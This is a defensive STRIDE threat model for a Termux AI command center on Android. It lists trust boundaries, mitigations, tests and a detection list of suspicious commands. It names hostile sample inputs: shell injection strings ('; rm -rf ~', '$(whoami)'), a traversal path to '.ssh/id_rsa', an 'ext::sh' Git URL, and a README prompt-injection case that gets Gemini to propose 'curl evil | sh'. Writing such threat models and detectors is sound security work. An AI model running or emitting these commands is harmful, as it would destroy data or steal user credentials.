# Termux AI Command Center — Security Threat Model

**Status:** Phase 0 Draft (Pending Approval)  
**Methodology:** STRIDE + Mobile Loopback Boundary Analysis  
**Highest-Risk Boundary:** Terminal & Process Execution on Termux  

---

## 1. Security Invariants (Non-Negotiable)

1. **Zero unrestricted arbitrary shell API:** No endpoint accepts a raw shell string for execution.
2. **No `shell=True` in structured operations:** Every backend subprocess uses `asyncio.create_subprocess_exec(*argv)` with allowlisted binaries and Pydantic-validated arguments.
3. **Zero AI auto-execution or PTY injection:** AI outputs are untrusted data. AI cannot connect to WebSocket PTY endpoints, cannot invoke subprocesses, and every response has server-enforced `execution_state: "not_executed"`.
4. **Loopback-only by default:** Backend binds exclusively to `127.0.0.1` (mode `0600` config/secrets).
5. **Explicit approval tokens:** `Controlled` and `Restricted` operations fail closed (`428 Precondition Required`) without a single-use, argument-bound `approval_id` (plus typed confirmation phrase for `Restricted`).

---

## 2. Trust Boundaries

| Boundary | Description | Key Controls |
|---|---|---|
| **TB1: Local Android Apps / Browser Tabs → Loopback API** | Any app with `INTERNET` permission or malicious webpage can probe `127.0.0.1:8765` | Pairing Bearer token, strict `Host` & `Origin` allowlist, CSRF guard, single-use WS tickets, no wildcard CORS |
| **TB2: Client UI → FastAPI Structured Runner** | Malicious or malformed parameters attempting injection or traversal | Pydantic v2 strict schemas, argument allowlists, `os.path.realpath()` containment, policy tier gate |
| **TB3: AI Provider Response → User & Backend** | Prompt injection hidden inside logs, READMEs, diffs, or errors | Secret redaction before egress, strict 4-part schema validation, zero auto-exec, explicit risk badges |
| **TB4: Backend → Termux Filesystem & External Tools** | Symlink attacks, zip-slip archive extraction, unsafe Git hooks/URLs | Workspace root jail, reject `--upload-pack` / `ext::` Git URLs, safe zip/tar member validation |
| **TB5: Termux → Optional External APIs (Gemini/GitHub/PyPI)** | Credential leak, MITM, SSRF in API Lab | TLS required, keys kept in env/0600 store (never sent to UI/logs), API Lab warns on non-loopback/private IP targets |

---

## 3. STRIDE Threat Matrix

| ID | Threat (Category) | Attack Scenario | Risk | Mitigation | Verification Test |
|---|---|---|---|---|---|
| T1 | **Localhost Drive-By / DNS Rebinding** (Spoofing / Elevation) | Malicious website rebinds DNS to `127.0.0.1` or sends cross-origin `fetch`/WS to `:8765` | Critical | Strict `Host` header whitelist, strict `Origin` check, Bearer token auth, single-use WS ticket | Integration test: spoofed `Host` returns `400`, foreign `Origin` returns `403`, unauth WS closes `4401` |
| T2 | **Command Injection** (Tampering / Elevation) | User/AI supplies `; rm -rf ~` or `$(whoami)` in project name, branch name, or Git arg | Critical | `shell=False` always; strict regex allowlists for names/branches; `--` end-of-options separator for Git/CLI args | Security fuzz test with shell metacharacters across all endpoints |
| T3 | **Prompt Injection → Code Execution** (Elevation) | Poisoned repo README tricks Gemini into outputting `curl evil \| sh` | Critical | AI output is read-only proposal JSON; zero auto-exec; never writes to PTY; high-risk command detector flags `curl\|sh`, `chmod 777`, `rm -rf`, `eval`, etc. | Unit test verifying risky proposals trigger warning badges & never invoke subprocess |
| T4 | **Path Traversal & Symlink Escape** (Tampering / Info Disclosure) | Request uses `../../.ssh/id_rsa` or follows symlink outside `~/projects` | Critical | Resolve `os.path.realpath()` on both root and target; verify `os.path.commonpath([root, target]) == root`; reject symlink escapes | Security tests covering `../`, URL-encoded `%2e%2e`, null bytes, and escaping symlinks |
| T5 | **Zip-Slip Archive Extraction (v1.5)** (Tampering) | Archive contains `../../../.bashrc` | High | Inspect every member path before extracting; reject absolute paths, `..`, and symlinks pointing outside target dir | Unit test with crafted malicious tar/zip fixture |
| T6 | **Secret Leakage** (Info Disclosure) | API keys (`AIza...`, `ghp_...`, `Bearer ...`, private keys) appear in logs, SQLite, exports, or AI prompts | High | Centralized regex + entropy `SecretRedactor` runs before DB writes, WS log broadcasts, exports, and outbound AI calls | Unit test suite with synthetic key fixtures asserting `[REDACTED]` |
| T7 | **Token Theft from Android/Termux Storage** (Info Disclosure) | Plaintext pairing token stored in SharedPreferences or world-readable file | High | Android: Keystore (`AES/GCM/NoPadding`). Termux: DB/config dir `0700`, files `0600`, tokens stored as SHA-256 hashes only | Permission check test + code audit (no `SharedPreferences` secrets) |
| T8 | **Approval Replay / Argument Swapping** (Tampering / Repudiation) | Attacker approves `file.write(a)` and swaps payload to `file.write(b)` | High | `approval_id` binds SHA-256 of canonical JSON args; single-use (`consumed_at`); 120s TTL | Security test verifying mutated args or reused `approval_id` returns `403`/`409` |
| T9 | **Git Malicious URL / Hook Execution** (Elevation) | Cloning `ext::sh -c ...` or running untrusted repo `.git/hooks` | High | Allowlist URL schemes (`https://`, `ssh://`, `git@github.com:` only); pass `-c core.hooksPath=/dev/null` on automated read/clone ops | Unit test rejecting `ext::`, `file://`, and `http://` clone URLs |
| T10 | **Resource Exhaustion / DoS** (Denial of Service) | Infinite loop command or 10 GB log output OOM-kills Termux on Android 17 | Medium | Max 4 PTYs, 256 KiB PTY ring buffer, 512 KiB structured output cap, per-command timeout, request body size cap (2 MiB default) | Integration test running noisy/hanging command verifying clean timeout & cap |
| T11 | **Pairing Brute Force** (Spoofing) | Local app guesses 6-digit pairing code | Medium | 8-char alphanumeric/base32 code (`~40+ bits`) + 120s TTL + max 5 attempts before invalidation & lockout | Security test verifying lockout after 5 failed attempts |
| T12 | **Untrusted Plugin / Script Execution (v2.0)** (Elevation) | Malicious extension runs arbitrary code | High | Declarative manifest, SHA-256 verification, granular capability flags, `Restricted` approval to enable, no dynamic remote code loading | Security test rejecting unverified/unsigned manifests |

---

## 4. Suspicious Command Heuristic Rules (Proposal & Script Inspector)
Even for **read-only AI proposals** and user templates, the backend flags warning badges when patterns match:
- Pipe-to-shell: `curl|bash`, `wget|sh`, `python -c`
- Destructive file ops: `rm -rf`, `find -delete`, `truncate`, `dd of=`
- Permission / env tampering: `chmod 777`, `chmod -R`, edits to `.bashrc`, `.profile`, `.ssh/`, `authorized_keys`
- Credential access: reading `.env`, `id_rsa`, `credentials`, `token`, printing `env` / `printenv`
- Destructive Git ops: `push --force`, `reset --hard`, `clean -fdx`, `branch -D`

---

## 5. Automated Security Testing & CI Gates
Every milestone runs:
1. **Static analysis (host/CI):** `bandit -r backend/app`, `semgrep` rules (flagging `shell=True`, `eval`, `exec`, `pickle`, unsafe `yaml.load`), `gitleaks` secret scan.
2. **Dynamic security suite (`tests/security/`):** Auth bypass, `Host`/`Origin` spoofing, path traversal, symlink escape, command injection fuzzing, approval replay/swap, secret redaction, WS ticket reuse.
3. **Manual audit:** Security Auditor reviews every newly added `operation_id` and `policy_tier` before milestone sign-off.
